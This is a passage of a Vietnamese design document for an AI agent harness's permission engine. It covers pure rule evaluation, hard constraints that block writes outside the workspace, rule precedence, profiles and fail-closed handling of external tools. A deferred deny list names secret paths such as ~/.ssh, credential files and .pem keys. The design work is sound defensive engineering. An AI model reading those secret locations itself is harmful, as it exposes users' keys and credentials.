# PERMISSIONS — Động cơ quyền

**Luật:** *tách MECHANISM khỏi POLICY.* **Không** sao chép ngữ nghĩa của sản phẩm tham chiếu một cách mù quáng.

> **Trạng thái:** bản này thay thế hoàn toàn bản trước. Sáu thay đổi kiến trúc:
> (a) `PermissionMode` **bị loại khỏi engine** — chế độ là **profile đã biên dịch thành rule**;
> (b) **ràng buộc cứng chạy TRƯỚC gợi ý tool** và **không gì ghi đè được**;
> (c) `updatedInput` **bị loại**;
> (d) ⭐ **đột biến biểu diễn bằng `ResourceAccess`, KHÔNG suy từ tên tool hay từ việc có đường dẫn**;
> (e) ⭐ **`PermissionEngine` thuần tuý thật sự** — I/O chuyển sang `PermissionCoordinator`;
> (f) ⭐ **trích xuất sự thật đi qua adapter do HARNESS đăng ký** — tool ngoài không tự khai báo an toàn.
> Không còn đoạn "cách cũ" nào lẫn trong bản này.

---

## 1. Mục tiêu

| # | mục tiêu |
|---|---|
| G-A | **Tất định** — cùng `(facts, rules, hint)` ⇒ cùng quyết định |
| G-B | **Giải thích được** — mọi quyết định có `reason` khác rỗng |
| G-C | **Fail-closed** — lỗi ⇒ DENY, không bao giờ ⇒ ALLOW |
| G-D | **Kiểm thử được không cần UI, không cần mock hệ thống tệp** — engine thuần |
| G-E | **Biên an toàn bất khả xâm phạm** — không rule, không tool nào vượt được |
| G-F | **Mở rộng được an toàn** — tool ngoài không tự chứng nhận mình vô hại |

⭐ Liên hệ `GOALS.md`: G-A/G-D phục vụ **G2** (tất định) và **test ngoại tuyến**; G-B phục vụ
**G3/G5** (minh bạch, quyền tường minh).

---

## 2. CƠ CHẾ vs CHÍNH SÁCH

```
MECHANISM  (PermissionEngine)
    · THUẦN TUÝ: không I/O, không ném, không tương tác
    · chỉ biết: facts · ràng buộc đã chạy · rule đã biên dịch · hint ĐÁNG TIN
    · KHÔNG biết tên profile · KHÔNG biết tên tool · KHÔNG chạm đĩa

POLICY     (PermissionProfile + ProfileCompiler + RuleStore)
    · là DỮ LIỆU, không phải mã
    · profile chỉ là PRESET có tên do con người đặt
    · biên dịch thành PermissionRule[] trước khi engine thấy
```

### 2.1 Sáu tầng, một chiều

```
   PermissionProfile          preset người đọc được: "ask", "plan", …
            │
            ▼
   ProfileCompiler            profile + CLI + session + persisted → rule[]
            │
            ▼
   PermissionRule[]           DỮ LIỆU thuần
            │
   ┌────────┴─────────────────────────────────────────┐
   │  PermissionCoordinator   ⭐ TẦNG DUY NHẤT CÓ I/O  │
   │      · validate input                            │
   │      · trích xuất sự thật ĐÁNG TIN               │
   │      · chuẩn hoá đường dẫn (realpath)            │
   │      · chạy RÀNG BUỘC CỨNG                       │
   │      · lấy hint đáng tin                         │
   └────────┬─────────────────────────────────────────┘
            ▼
   PermissionEngine           ⭐ THUẦN TUÝ — chỉ đánh giá rule
            │
            ├─ allow ──► execute
            ├─ deny  ──► ToolResult(isError)
            └─ ask   ──► ApprovalResolver
                              │
                              ├─ allow-once
                              ├─ allow-and-save ──► RuleStore
                              └─ deny
```

⭐⭐ **`PermissionEngine` không có `mode()`, `setMode()`, `modeDefault()`, không `switch(mode)`.**
Profile được biên dịch trước. Muốn thêm chế độ ⇒ **thêm dữ liệu**, không sửa engine.

⭐⭐ **`PermissionEngine` không chạm đĩa.** Mọi `realpath` xảy ra ở `PermissionCoordinator`. Đây là
điều làm G-D khả thi: test engine **không cần mock hệ thống tệp**.

---

## 3. Kiến trúc quyền

| thành phần | loại | I/O? | biết gì | KHÔNG biết |
|---|---|---|---|---|
| **`PermissionProfile`** | dữ liệu | — | tên preset + rule | facts, tool |
| **`ProfileCompiler`** | thuần | ✗ | profile, override | tool, facts |
| **`RuleStore`** | trạng thái | ✓ | rule đã persist | tool, facts |
| **`PermissionCoordinator`** | điều phối | ✓ | tool, input, đĩa, constraint, engine | profile |
| **`TrustedToolPermissionAdapter`** | điều phối | ✓ | schema của **một** tool | rule, profile |
| **`HardConstraint`** | **thuần** | ✗ | facts, workspace root | rule, profile, **tool** |
| **`PermissionEngine`** | **THUẦN** | ✗ | facts, rules, hint | **profile, tool, đĩa, UI** |
| **`ApprovalResolver`** | hiệu ứng | ✓ | UI, người dùng | rule engine |

⭐ `PermissionEngine.evaluate()` là **hàm thuần**: cùng request ⇒ cùng decision. Không I/O, không
đồng hồ, không ngẫu nhiên, **không ném** (mọi lỗi đã bị chặn ở coordinator).

---

## 4. Kiểu chuẩn tắc

> Bản `.ts` đầy đủ: `design/permission-types.ts`.

### 4.1 `PermissionDecision` — union phân biệt

```ts
type PermissionDecision =
  | { kind: "allow"; reason: string; matchedRule?: PermissionRule }
  | { kind: "deny";  reason: string; matchedRule?: PermissionRule }
  | { kind: "ask";   reason: string; suggestedRule?: PermissionRule };
```

| # | vì sao union phân biệt thay vì `enum` + trường tuỳ chọn |
|---|---|
| 1 | **Tổ hợp bất hợp lệ trở thành bất khả biểu diễn** |
| 2 | Metadata riêng của ASK chỉ tồn tại khi ASK |
| 3 | TypeScript duyệt vét cạn theo `kind` |
| 4 | Test rõ hơn — assertion theo `kind` |

### 4.2 `ApprovalResolution` — tách khỏi `PermissionDecision`

```ts
type ApprovalResolution =
  | { kind: "allow-once" }
  | { kind: "allow-and-save"; rule: PermissionRule }
  | { kind: "deny" };
```

⭐ `PermissionDecision` là **phán quyết chính sách**; `ApprovalResolution` là **hành vi người dùng**.
Engine không bao giờ tạo ra `ApprovalResolution`.

### 4.3 ⛔ Không có `updatedInput`

Engine **không bao giờ** thay thế ngữ nghĩa hành động được yêu cầu. Bất biến **P9**.

---

## 5. Truy cập tài nguyên — mô hình chuẩn hoá

### 5.1 ⭐ SỰ TỒN TẠI CỦA ĐƯỜNG DẪN **KHÔNG** NGỤ Ý ĐỘT BIẾN

⛔ **Thiết kế cũ `describeTargetPath != null ⇒ file-write` là SAI.** `Read` cũng có đích.

⛔ **Không** suy đột biến từ: tên tool · việc có `path` · quy ước đặt tên tuỳ ý.

```ts
type FileOperation = "read" | "write" | "create" | "delete";

interface FileResourceAccess {
  kind: "filesystem";
  operation: FileOperation;      // ⭐ NGUỒN SỰ THẬT DUY NHẤT
  requestedPath: string;         // có thể tương đối, chưa chuẩn hoá
  canonicalPath?: string;        // CHỈ khi đích TỒN TẠI
  canonicalParentPath?: string;  // luôn có khi chuẩn hoá thành công
}

interface ProcessResourceAccess {
  kind: "process";
  operation: "execute";
}

type ResourceAccess = FileResourceAccess | ProcessResourceAccess;

interface PermissionFacts {
  toolName: string;              // ⭐ CHỈ để hiển thị
  readOnly: boolean;             // ⭐ CHỈ là gợi ý — KHÔNG BAO GIỜ cho logic an toàn
  resources: readonly ResourceAccess[];   // ⭐ NGUỒN SỰ THẬT DUY NHẤT
  command?: CommandFacts;
  scope?: string;
}
```

### 5.2 Ánh xạ tool → tài nguyên

| tool | `resources` |
|---|---|
| `Read` | `[{filesystem, read, <path>}]` |
| `Write` (file tồn tại) | `[{filesystem, write, <path>}]` |
| `Write` (file mới) | `[{filesystem, **create**, <path>}]` |
| `Edit` | `[{filesystem, write, <path>}]` |
| `Glob` | `[{filesystem, read, <pattern-root>}]` |
| `Grep` | `[{filesystem, read, <search-root>}]` |
| `Bash` | `[{process, execute}]` ⛔ **KHÔNG tự khai đường dẫn** |

⛔ **Bash KHÔNG được tự khai đường dẫn tệp chỉ vì văn bản lệnh có chứa một đường dẫn.** Bash là
`process/execute` thuần. Đường dẫn nằm trong lệnh là **ngữ nghĩa shell**, không phải tài nguyên
có cấu trúc. Xem §15.

⭐ **`create` vs `write` là phân biệt có chủ đích.** `write` giả định đích tồn tại ⇒ `realpath`
được. `create` biết trước là đích chưa có ⇒ phải dùng tổ tiên gần nhất (§14.2).

### 5.3 `toolName` và `readOnly` **không phải** đầu vào an toàn

⭐⭐ **Đây là bất biến P11.** Hai trường này **chỉ để hiển thị và chẩn đoán**. Không `HardConstraint`
nào, không `selectWinner` nào, không `matchRule` nào được đọc chúng để quyết định.

Phản ví dụ bị cấm:

```
if facts.readOnly: return PASS           # ⛔ tool ngoài khai readOnly=true ⇒ vượt biên
if facts.toolName == "Read": return PASS # ⛔ hard-code tên tool
```

---

## 6. Ranh giới trích xuất ĐÁNG TIN

### 6.1 ⭐ Vấn đề

`ToolDescriptor` là **điểm mở rộng**. Một tool MCP/plugin/bên ngoài trong tương lai **không được**
thoát ràng buộc cứng chỉ bằng cách khai:

```
readOnly = true
mutationKind = "read"
requiresPermission = false
```

### 6.2 Giải pháp: adapter do HARNESS đăng ký

```ts
interface TrustedToolPermissionAdapter {
  /** ⭐ ĐƯỢC PHÉP dẫn xuất. ⛔ KHÔNG ĐƯỢC viết lại input (P9). */
  deriveFacts(
    validatedInput: JsonValue,
    context: PermissionPreparationContext,
  ): Promise<PermissionFacts>;

  /** ⭐ Gợi ý THUẦN. CHỈ được tin khi toolOrigin === "harness". */
  permissionHint?(
    validatedInput: JsonValue,
    facts: PermissionFacts,
  ): TrustedPermissionHint;
}

interface RegisteredTool {
  descriptor: ToolDescriptor;
  permission: TrustedToolPermissionAdapter;   // ⭐ do HARNESS đăng ký
}
```

⭐⭐ **Sự thật quyền KHÔNG đến từ descriptor.** Nó đến từ **adapter do harness viết**. Tool bên
ngoài có descriptor, nhưng **không** có adapter đáng tin.

### 6.3 Mặc định thận trọng cho tool ngoài

```
toolOrigin == "harness"   → adapter đáng tin ⇒ facts chính xác, hint được tin
toolOrigin == "external"  → ⛔ KHÔNG có adapter đáng tin
                             ⇒ facts = THẬN TRỌNG TỐI ĐA:
                                 resources = [{kind:"process", operation:"execute"}]
                                 command   = { exactText: <input thô đã băm>, shellSyntaxDetected: true }
                             ⇒ hint BỊ BỎ QUA HOÀN TOÀN
```

⭐⭐ **Tool ngoài không có adapter mặc định là `process/execute`.** Nghĩa là nó chịu đúng mức thận
trọng như `Bash` — không tự chứng nhận vô hại. Đây là **fail-closed theo cấu trúc**: để được đối
xử nhẹ hơn, phải có người **viết adapter**, không phải khai một trường.

| `toolOrigin` | adapter | hint được tin? | `resources` |
|---|---|---|---|
| `harness` | có | ✅ | chính xác |
| `harness` | thiếu (lỗi lập trình) | ⛔ | thận trọng tối đa |
| `external` | có (do harness viết) | ✅ | chính xác |
| `external` | **thiếu** | ⛔ | **thận trọng tối đa** |

⚠️ **Ghi chú thiết kế:** cột "`external` + adapter" nghĩa là harness **chủ động viết** adapter cho
một tool ngoài. Đó là hành động có chủ đích của người phát triển harness — không phải thứ tool tự
làm được.

---

## 7. Ràng buộc cứng

⭐⭐ **Ràng buộc cứng thuộc HARNESS. Chúng chạy TRƯỚC mọi thứ khác và không gì ghi đè được.**

```ts
interface HardConstraint {
  readonly name: string;
  evaluate(
    facts: PermissionFacts,
    context: PermissionPreparationContext,
  ): HardConstraintResult;
}

type HardConstraintResult = { kind: "pass" } | { kind: "deny"; reason: string };
```

⛔ **`HardConstraint` KHÔNG nhận `ToolDescriptor`.** Nếu nhận, nó có đường để hard-code tên tool —
vi phạm P8. Nó chỉ thấy `facts` (đã chuẩn hoá) và `context`.

### 7.1 `WorkspaceWriteBoundary` — chạy trên TÀI NGUYÊN

```
evaluate(facts, context):
    for resource in facts.resources:
        if resource.kind != "filesystem": continue
        if resource.operation == "read": continue        # ⭐ đọc ngoài ws ĐƯỢC PHÉP

        # operation ∈ {write, create, delete}
        anchor = resource.canonicalParentPath ?? resource.canonicalPath
        if anchor == undefined:
            return DENY("không chuẩn hoá được đích " + resource.requestedPath)

        if not isInside(anchor, context.workspaceRootRealPath):
            return DENY("ghi ra ngoài workspace: " + anchor)

    return PASS
```

⭐⭐ **Hai quyết định then chốt:**

1. **Duyệt `facts.resources`, KHÔNG hỏi "tool này có phải writer không".** Đây là điều tránh
   hard-code `Read`/`Write`/`Edit`.
2. **`read` được bỏ qua.** Đọc ngoài workspace là hợp lệ (§1.1 — không có ràng buộc cứng nào cho
   đọc ở MVP). Nếu chính sách muốn chặn, đó là **rule**, không phải ràng buộc cứng.
3. **`delete` áp cùng biên như `write`.**

⭐ **Chỉ MỘT constraint ở MVP.** Constraint tương lai thêm độc lập, không sửa engine:

| constraint (DEFERRED) | chặn gì |
|---|---|
| `EnvVariableBoundary` | đọc biến môi trường nhạy cảm |
| `NetworkEgressBoundary` | lệnh gọi mạng ngoài allowlist |
| `SecretPathBoundary` | chạm `~/.ssh`, `*credentials*`, `*.pem` |

### 7.2 ⚠️ Đây là `DENY`, không phải `ASK`

Bản trước trả `ASK`. Nay là **`DENY`** vì ràng buộc cứng **không thể bị vượt bằng cách bấm "đồng
ý"**. Nếu người dùng thật sự cần ghi ra ngoài, họ phải **chạy harness với `workspaceRoot` khác** —
một hành động có chủ đích ở tầng khởi động, không phải một cú click giữa phiên.

---

## 8. Rule và matcher

### 8.1 `PermissionRule`

```ts
interface PermissionRule {
  id: string;
  decision: "allow" | "ask" | "deny";
  match: RuleMatch;
  source: RuleSource;
  priority: number;
  reason: string;
}
```

### 8.2 `RuleMatch`

```ts
interface RuleMatch {
  tool?: string | string[];      // ⭐ khuyến nghị BỎ ở MVP (§8.5)
  pathPattern?: string;          // ⛔ CHỈ khớp FileResourceAccess — KHÔNG áp cho Bash
  command?: CommandMatcher;      // ⛔ v0.1: chỉ dạng `exact`
  readOnlyOnly?: boolean;
  scope?: string;
}
```

### 8.3 ⛔ Không có `inputPredicate`

Không có ngôn ngữ biểu thức tuỳ ý: bề mặt tấn công mới, có thể bị lạm dụng để vượt kiểm tra, khó
giải thích cho người dùng. Bất biến **P13**. Mở rộng để **DEFERRED** (§19).

### 8.4 ⛔ Không có `updatedInput`

Xem §4.3. Bất biến **P9**.

### 8.5 ⭐ Khuyến nghị: **BỎ `match.tool` ở MVP**

| # | lý do |
|---|---|
| 1 | ⭐ **Khớp theo TÀI NGUYÊN là chặt hơn.** `{readOnlyOnly:true}` bắt mọi tool chỉ đọc — kể cả tool thêm sau. `{tool:"Read"}` chỉ bắt `Read`. |
| 2 | **Tránh hard-code tên tool vào chính sách.** Tên tool là chi tiết triển khai; tài nguyên là ngữ nghĩa. |
| 3 | **Nhất quán với P7/P8.** Engine không biết tên tool; chính sách cũng không nên. |
| 4 | **Tool ngoài không có tên ổn định.** Rule theo tên sẽ âm thầm ngừng khớp. |

**Giữ `tool` là tuỳ chọn** để không phá vỡ tính biểu đạt — nhưng **profile MVP không dùng nó**
(§10.1). Xem **OD-6**.

⚠️ **Hệ quả:** `RuleMatch` khớp theo `readOnlyOnly`, `pathPattern`, `command`, `scope`. Đây là
**quyết định thiết kế**, không phải thiếu sót.

---

## 9. Thứ tự ưu tiên rule

⭐⭐ **KHÔNG dựa vào thứ tự duyệt mảng.** `selectWinner` là **hàm thuần, kiểm thử độc lập được**.

### 9.1 Thang quyết định

```
tầng 0   RÀNG BUỘC CỨNG        — ngoài hệ rule, đã chạy trước (§7)
tầng 1   SOURCE PRECEDENCE     CLI > SESSION > PERSISTED > PROFILE > BUILTIN
tầng 2   PRIORITY SỐ           cao hơn thắng
tầng 3   ĐỘ ĐẶC HIỆU MATCHER   §9.3
tầng 4   FAIL-CLOSED           DENY > ASK > ALLOW
tầng 5   RULE ID               so từ điển — CHỈ để tất định
```

### 9.2 ⭐ Nguồn: `SESSION` **thắng** `PERSISTED`

```
CLI  >  SESSION  >  PERSISTED  >  PROFILE  >  BUILTIN
 5        4           3            2          1
```

⚠️ **`CLI` = 5 là hạng CAO NHẤT.** Đây là thứ tự **giảm dần**; `selectWinner` chọn `maxSourceRank`.

**Lý do cụ thể:**

| # | lý do |
|---|---|
| 1 | ⭐ **Thay đổi gần đây nhất thắng.** `SESSION` là ý định **mới nhất** của người dùng; cấu hình persist có thể đã cũ hàng tháng. |
| 2 | **Siết được.** `SESSION` phải có khả năng **tạm thời siết chặt** cấu hình bền vững. Nếu `PERSISTED` thắng, người dùng **không thể** thu hẹp quyền giữa phiên — họ phải sửa file cấu hình. |
| 3 | **Khớp trực giác.** "Tôi vừa nói `deny` cho việc này" phải thắng "tôi đã `allow` nó sáu tháng trước". |
| 4 | **`CLI` vẫn trên hết.** Cờ dòng lệnh là ý định mạnh nhất — vượt cả session. |

⚠️ **Đánh đổi được chấp nhận:** một `allow-and-save` trong phiên có thể **tạm thời** ghi đè cấu
hình persist. Điều này **chấp nhận được** vì (a) nó hiện trong lịch sử phiên, (b) nó biến mất khi
đóng phiên, (c) người dùng chủ động chọn "cho phép tương tự".

⚠️ **`HardConstraint` vẫn trên MỌI nguồn** — tầng 0.

### 9.3 ⭐ Điểm đặc hiệu — thang rời rạc

| bậc | mẫu | ví dụ |
|---|---|---|
| **4** | `pathPattern` chính xác **hoặc** `command.exact` | `exact "git status"` |
| **3** | `pathPattern` glob | `<ws>/**` |
| **2** | `readOnlyOnly` hoặc `scope` | `readOnlyOnly:true` |
| **1** | chỉ `tool` | `tool:"Bash"` |
| **0** | khớp mọi thứ | `{}` |

```
specificity(match):
    s = 0
    if match.pathPattern: s += isExactLiteral(match.pathPattern) ? 4 : 3
    if match.command:     s += 4
    if match.readOnlyOnly: s += 2
    if match.scope:        s += 2
    if match.tool:         s += 1
    return s
```

⚠️ **Trần đặc hiệu = 4 (một tiêu chí), không cộng dồn thành 8.** Lấy **max** của các tiêu chí,
không lấy **tổng** — nếu tổng, một rule khớp hai tiêu chí yếu sẽ thắng một rule khớp một tiêu chí
mạnh, điều này khó giải thích.

```
specificity(match) = max của các mức hiện diện    # 0..4
```

### 9.4 `selectWinner`

```
selectWinner(matched):
    if matched.isEmpty(): return null

    m = maxSourceRank(matched)                       # tầng 1
    matched = matched.filter(r -> sourceRank(r) == m)

    p = maxPriority(matched)                         # tầng 2
    matched = matched.filter(r -> r.priority == p)

    s = maxSpecificity(matched)                      # tầng 3
    matched = matched.filter(r -> specificity(r.match) == s)

    d = maxDecisionRank(matched)                     # tầng 4: DENY=3, ASK=2, ALLOW=1
    matched = matched.filter(r -> decisionRank(r.decision) == d)

    return matched.sortBy(r -> r.id)[0]              # tầng 5 — chỉ để tất định
```

⛔ **Không thoát sớm khi gặp DENY.** Phải thu **hết** `matched` rồi mới chọn — nếu không, một rule
DENY ưu tiên **thấp** sẽ thắng một rule ALLOW ưu tiên **cao**, và `selectWinner` không kiểm thử
độc lập được. Bản trước mắc đúng lỗi này.

⚠️ **Tầng 5 tồn tại chỉ để tất định.** Nếu phân xử bằng `id` xảy ra thường xuyên thì bộ rule đang
mơ hồ — đó là lỗi thiết kế chính sách, không phải tính năng.

---

## 10. Profile

⭐⭐ **Profile là DỮ LIỆU.** Toàn bộ định nghĩa năm preset — không hàm, không `if`.

### 10.1 Năm profile, biểu diễn bằng rule

```
PROFILE "ask":
  R-ask-1  ALLOW  match{readOnlyOnly:true}          "thao tác chỉ đọc"
  R-ask-2  ASK    match{}                           "mặc định hỏi trước khi thay đổi"

PROFILE "allow-edits":
  R-ae-1   ALLOW  match{readOnlyOnly:true}          "thao tác chỉ đọc"
  R-ae-2   ALLOW  match{pathPattern:"<ws>/**"}      "sửa trong workspace"
  R-ae-3   ASK    match{}                           "mọi thứ còn lại"

PROFILE "plan":
  R-pl-1   ALLOW  match{readOnlyOnly:true}          "thao tác chỉ đọc"
  R-pl-2   DENY   match{}                           "plan không thay đổi gì"

PROFILE "deny-prompts":        # CI / chạy không người trực
  R-dp-1   ALLOW  match{readOnlyOnly:true}          "đọc an toàn"
  R-dp-2   DENY   match{}                           "mọi thứ khác: chặn, KHÔNG hỏi"

PROFILE "trusted":             # tên cũ "bypass" — xem §10.3
  R-tr-1   ALLOW  match{}                           "cho phép sau khi qua ràng buộc cứng"
```

⭐⭐ **`readOnlyOnly` thay cho danh sách tên tool.** Bản trước viết `tool:["Read","Glob","Grep"]`.
Bản này viết `readOnlyOnly:true` — **cùng ngữ nghĩa, không hard-code tên**, và tự động bao gồm
tool chỉ đọc thêm sau này. Đây là hệ quả trực tiếp của §8.5.

⭐ **`plan` = 2 rule thay vì 4.** `DENY match{}` bao trùm `Bash` và mọi ghi — không cần liệt kê.

### 10.2 `ProfileCompiler`

```ts
interface ProfileCompiler {
  compile(profile: PermissionProfile, overrides: PermissionRule[]): PermissionRule[];
}
```

```
compile(profile, overrides):
    rules = [...profile.rules, ...overrides]
    assertNoDuplicateIds(rules)      # lỗi ⇒ ném (fail-closed ở tầng gọi)
    return rules                     # ⭐ KHÔNG sắp xếp, KHÔNG lọc
```

⭐ **Compiler KHÔNG sắp xếp và KHÔNG lọc.** Mọi phân xử nằm ở `selectWinner` (§9.4). Nếu compiler
lọc bớt, ta có **hai** nơi quyết định — đúng thứ kiến trúc này muốn tránh.

### 10.3 ⚠️ `bypass` → **`trusted`**

Bản trước mâu thuẫn: "bypass cho phép mọi thứ" **và** "ghi ngoài workspace không bao giờ tự động
cho phép". Không thể cùng đúng.

**MVP CHỌN: RÀNG BUỘC CỨNG KHÔNG THỂ BỊ BỎ QUA.**

| `trusted` làm | `trusted` KHÔNG làm |
|---|---|
| ✅ không hỏi cho kiểm tra chính sách thông thường | ⛔ không bỏ qua `WorkspaceWriteBoundary` |
| ✅ tự động cho phép thao tác **đã qua** ràng buộc cứng | ⛔ không cho phép ghi ngoài workspace |
| ✅ chạy không người trực | ⛔ không đổi `workspaceRoot` |

⭐ **Cơ chế: `trusted` hoạt động CHỈ BẰNG DỮ LIỆU** — rule `R-tr-1 ALLOW match{}`. Không phải nhánh
`if` trong engine. Ràng buộc cứng chạy trước rule ⇒ tự động thắng. **Đây là bằng chứng kiến trúc
đúng: một profile mạnh nhất vẫn không cần engine biết đến nó.**

⭐ **Tên `trusted` chọn thay `bypass`** vì `bypass` hứa hơn những gì nó làm. Nếu giữ `bypass`, định
nghĩa bắt buộc: *"bỏ qua LỜI NHẮC chính sách, KHÔNG bỏ qua ràng buộc an toàn cứng."*

### 10.4 `deny-prompts` — bổ sung của harness

Sản phẩm tham chiếu không có chế độ "không bao giờ hỏi, chỉ chặn". Đây chính xác là thứ cần cho **CI**. Khác
`plan`: `plan` là *ý định người dùng* (đang lập kế hoạch); `deny-prompts` là *điều kiện môi trường*
(không có ai để hỏi).

---

## 11. `PermissionEngine` — THUẦN TUÝ

```ts
interface PermissionEvaluationRequest {
  facts: PermissionFacts;
  rules: readonly PermissionRule[];
  /** ⭐ CHỈ có khi toolOrigin === "harness". */
  hint?: TrustedPermissionHint;
}

interface PermissionEngine {
  evaluate(request: PermissionEvaluationRequest): PermissionDecision;
}
```

⛔ **Engine KHÔNG được:** gọi `realpath` · chạm hệ thống tệp · gọi UI · persist rule · parse input
tool · biết tên profile · biết tên tool cụ thể · ném.

⛔ **Engine KHÔNG có:** `mode()` · `setMode()` · `addRule()` · `removeRule()` · `rules()`.

### 11.1 Thuật toán

```
evaluate({facts, rules, hint}):

    # ── 1. Hint đáng tin (đã qua ràng buộc cứng ở coordinator) ──
    if hint != null and hint.requiresPermission == false:
        return ALLOW(reason = hint.reason)

    # ── 2. Khớp rule ────────────────────────────────────────────
    matched = allMatchingRules(rules, facts)
    winner  = selectWinner(matched)

    # ── 3. Kết luận ─────────────────────────────────────────────
    if winner != null:
        return decisionFromRule(winner)      # allow|ask|deny + reason + matchedRule

    return ASK(reason = "Không có rule quyền nào khớp")
```

⭐⭐ **Engine chỉ còn HAI bước.** Mọi thứ khác — validate, facts, realpath, ràng buộc cứng, hint —
đã xảy ra ở coordinator. Đây là ý nghĩa của "engine thuần tuý thật sự".

⚠️ **`hint` chỉ được tin khi nó đến từ adapter do harness đăng ký.** Coordinator chịu trách nhiệm
**không đặt `hint` vào request** nếu `toolOrigin != "harness"`. Engine tin `request.hint` vô điều
kiện vì nó là **hàm thuần của một request đã được chuẩn bị**.

---

## 12. `PermissionCoordinator`

⭐⭐ **Tầng DUY NHẤT có I/O.** Tách khỏi engine để engine test được mà không cần mock đĩa (G-D).

```ts
interface PermissionCoordinator {
  prepare(
    tool: RegisteredTool,
    rawInput: JsonValue,
    context: PermissionPreparationContext,
  ): Promise<PreparedEvaluation>;

  evaluate(
    tool: RegisteredTool,
    rawInput: JsonValue,
    context: PermissionPreparationContext,
  ): Promise<PermissionOutcome>;
}

/** ⭐ ĐÓNG BĂNG — dùng cho cả đánh giá LẪN thực thi (P9). */
interface PreparedEvaluation {
  validatedInput: JsonValue;     // ⭐ ĐỐI TƯỢNG CHÍNH XÁC execute() sẽ nhận
  facts: PermissionFacts;
  hint?: TrustedPermissionHint;
  preparationError?: { reason: string };
}
```

### 12.1 Thuật toán `prepare`

```
prepare(tool, rawInput, context):

    # ── 1. VALIDATE ─────────────────────────────────────────
    try:
        r = tool.descriptor.validateInput(rawInput)
    catch e: return { preparationError: "validateInput lỗi: " + e.message }
    if not r.ok:
        return { preparationError: "input không hợp lệ: " + r.message }

    validatedInput = r.value          # ⭐ ĐÓNG BĂNG — input DUY NHẤT được dùng tiếp
    frozen = deepFreeze(validatedInput)

    # ── 2. TRÍCH XUẤT SỰ THẬT ĐÁNG TIN ──────────────────────
    try:
        facts = await extractFacts(tool, frozen, context)
    catch e: return { preparationError: "không dẫn xuất được sự thật: " + e.message }

    # ── 3. CHUẨN HOÁ ĐƯỜNG DẪN ──────────────────────────────
    try:
        facts = canonicalizeResources(facts, context)
    catch e: return { preparationError: "chuẩn hoá đường dẫn lỗi: " + e.message }

    # ── 4. RÀNG BUỘC CỨNG — TRƯỚC MỌI THỨ KHÁC ──────────────
    for c in context.hardConstraints:
        try: res = c.evaluate(facts, context)
        catch e: return { preparationError: "ràng buộc '" + c.name + "' lỗi: " + e.message }
        if res.kind == "deny":
            return { preparationError: res.reason, deniedBy: c.name }

    # ── 5. HINT ĐÁNG TIN ────────────────────────────────────
    hint = undefined
    if isTrusted(tool, context):                 # ⭐ CHỈ toolOrigin == "harness"
        try: hint = tool.permission.permissionHint?.(frozen, facts)
        catch e: return { preparationError: "permissionHint lỗi: " + e.message }

    return { validatedInput: frozen, facts, hint }
```

### 12.2 Thuật toán `evaluate`

```
evaluate(tool, rawInput, context):
    prepared = await prepare(tool, rawInput, context)

    if prepared.preparationError != undefined:
        return { kind:"deny",
                 decision: DENY(prepared.preparationError),
                 prepared }                       # ⭐ fail-closed (P2)

    request = { facts: prepared.facts, rules: context.rules, hint: prepared.hint }
    decision = engine.evaluate(request)           # ⭐ THUẦN

    return { kind: decision.kind, decision, prepared }
```

⭐⭐ **Fail-closed nằm ở coordinator, KHÔNG ở engine.** Engine không có nhánh lỗi vì **không thể
lỗi**. Điều này làm engine kiểm thử được bằng cách gọi trực tiếp — không mock, không try/catch.

### 12.3 ⭐ `extractFacts` — ranh giới tin cậy

```
extractFacts(tool, frozenInput, context):

    if context.toolOrigin == "harness":
        return await tool.permission.deriveFacts(frozenInput, context)

    # ⛔ TOOL NGOÀI — KHÔNG có adapter đáng tin
    #    Mặc định thận trọng tối đa: coi như tiến trình chạy lệnh tuỳ ý.
    return {
        toolName: tool.descriptor.name,           # chỉ hiển thị
        readOnly: false,                          # ⛔ KHÔNG tin descriptor
        resources: [{ kind: "process", operation: "execute" }],
        command: {
            exactText: hashOf(canonicalJson(frozenInput)),   # ⭐ không thể đoán trước
            shellSyntaxDetected: true
        }
    }
```

⭐⭐ **Vì sao `exactText` là **hash** của input cho tool ngoài:** nếu ta dùng chính văn bản input,
một rule `exact` do người dùng lưu có thể vô tình khớp. Hash khiến **mọi lần gọi tool ngoài đều
không khớp rule `exact` nào** ⇒ luôn rơi xuống `ASK` (hoặc `DENY` theo profile). Đây là **bất khả
tổng quát hoá có chủ đích**.

⚠️ **Hệ quả:** tool ngoài **luôn** `ASK`/`DENY` cho tới khi có người viết adapter. Đó là mục tiêu.

---

## 13. `ApprovalResolver`

```ts
interface ApprovalResolver {
  resolve(
    ask: Extract<PermissionDecision, { kind: "ask" }>,
    request: PermissionRequest,
    context: PermissionPreparationContext,
  ): Promise<ApprovalResolution>;
}
```

⭐ **Nơi DUY NHẤT** biết terminal, prompt, EventBus, người dùng. Thay được bằng bản tự động (test)
hoặc bản từ chối mọi thứ (`deny-prompts`).

### 13.1 ⭐ ASK **không** luôn có rule persist được

⛔ Bản trước khẳng định "mọi ASK đều có `persistableRule`". **Đã bỏ.**

| trường hợp | vì sao không tổng quát hoá được |
|---|---|
| lệnh Bash sinh tự động, nguy hiểm | mẫu sẽ quá rộng hoặc vô nghĩa |
| đường dẫn dùng một lần | rule persist vô dụng |
| lệnh chứa secret/token | **không bao giờ được ghi xuống đĩa** |
| yêu cầu quá rộng để tổng quát an toàn | "cho phép mọi `Bash`" ≠ điều người dùng muốn |

```
suggestedRule VẮNG  ⇒ UI chỉ hiện: [Cho phép một lần] [Từ chối]
suggestedRule CÓ    ⇒ UI hiện:     [Cho phép một lần] [Cho phép tương tự] [Từ chối]
```

⭐ **`suggestedRule` do `ApprovalResolver` tạo, KHÔNG do engine** — engine không biết người dùng sẽ
chọn gì. Điều này giữ engine thuần.

---

## 14. An toàn hệ thống tệp

### 14.1 `workspaceRootRealPath` — chuẩn hoá MỘT LẦN

```
workspaceRootRealPath = realpath(workingDirectory)      # ⭐ lúc khởi tạo phiên
nếu lỗi: KHỞI ĐỘNG THẤT BẠI (không chạy với workspace không xác định được)
```

⭐ Nằm trong `PermissionPreparationContext`, **không** tính lại mỗi lần đánh giá. Lý do: tất định
(P7/G-A) và tránh một `realpath` hỏng giữa phiên làm đổi biên an toàn.

### 14.2 ⭐ Chuẩn hoá đích — leo lên **tổ tiên gần nhất TỒN TẠI**

⛔ **`realpath(dirname(target))` KHÔNG ĐỦ.** Thư mục cha tức thời cũng có thể chưa tồn tại:

```
/repo/new/a/b/file.txt        # /repo tồn tại; new/a/b CHƯA tồn tại
   └── dirname = /repo/new/a/b  → realpath NÉM ENOENT
```

**Mô hình đúng:**

```
canonicalizeFileAccess(requestedPath, operation, workspaceRoot):

